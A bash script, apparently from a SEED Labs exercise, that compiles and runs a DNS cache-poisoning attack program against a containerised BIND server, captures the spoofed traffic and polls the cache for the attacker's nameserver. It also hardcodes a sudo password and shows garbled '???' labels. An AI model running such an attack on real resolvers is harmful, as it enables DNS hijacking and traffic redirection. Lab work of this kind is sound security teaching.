#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
cd /home/seed/lab13/remote/volumes || exit 1
sed -i 's/#define SPOOF_PER_REQUEST  50/#define SPOOF_PER_REQUEST  300/' attack.c
gcc -O2 -o attack attack.c || exit 1
echo "build ok"
IFACE=$(ip -br addr | awk '/10\.9\.0\.1\//{print $1; exit}')
c local-dns-server-10.9.0.53 rndc flush
c user-10.9.0.5 dig example.com NS +short > /dev/null
echo "=== ??? BIND ??????"
c local-dns-server-10.9.0.53 pkill tcpdump 2>/dev/null
printf 'dees\n' | $D docker exec -d local-dns-server-10.9.0.53 tcpdump -i eth0 -n -c 50 -w /tmp/q3.pcap 'udp and src port 33333'
sleep 1
printf 'dees\n' | $D docker exec -d -w /volumes seed-attacker timeout 6 ./attack $IFACE
sleep 5
c local-dns-server-10.9.0.53 pkill -INT tcpdump
sleep 1
c local-dns-server-10.9.0.53 tcpdump -r /tmp/q3.pcap -nn 2>&1 | head -4

echo "=== ??? 60 ?"
c local-dns-server-10.9.0.53 rndc flush
c user-10.9.0.5 dig example.com NS +short > /dev/null
printf 'dees\n' | $D docker exec -d -w /volumes seed-attacker timeout 60 ./attack $IFACE
for i in $(seq 1 6); do
  sleep 10
  c local-dns-server-10.9.0.53 rndc dumpdb -cache > /dev/null 2>&1
  n=$(c local-dns-server-10.9.0.53 grep -c "ns.attacker32.com" /var/cache/bind/dump.db)
  echo "t=${i}0s hits=$n"
  [ "$n" != "0" ] && break
done
c seed-attacker pkill -f attack 2>/dev/null
echo "--- ??"
c user-10.9.0.5 dig www.example.com +short
c user-10.9.0.5 dig mail.example.com +short
c user-10.9.0.5 dig @ns.attacker32.com www.example.com +short
echo "=== DONE"